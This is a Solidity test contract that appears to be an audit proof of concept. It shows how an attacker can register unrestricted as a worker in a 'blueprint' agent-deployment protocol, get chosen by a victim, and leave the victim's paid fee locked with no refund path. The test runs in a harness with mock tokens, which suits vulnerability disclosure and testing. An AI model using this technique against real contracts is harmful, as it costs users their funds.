// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L00_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Admin configures payment token and cost (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker registers a fake worker public key (unrestricted)
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        // Attacker now appears in the public worker list
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not in worker list");

        // Victim funds and approves the protocol payment token
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Victim selects attacker as private worker and pays for agent creation
        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "base64Proposal", attacker, "https://server", address(mockToken)
        );

        // Deployment request is stuck at Pickup with attacker as worker
        (, address w) = blueprint.requestDeploymentStatus(reqId);
        assertEq(w, attacker, "worker not attacker");
        assertEq(bytes(blueprint.getDeploymentProof(reqId)).length, 0, "attacker deployed");

        // Victim's fee was forwarded to fee collection wallet with no refund path
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            100e18,
            "fee not paid"
        );
    }
}
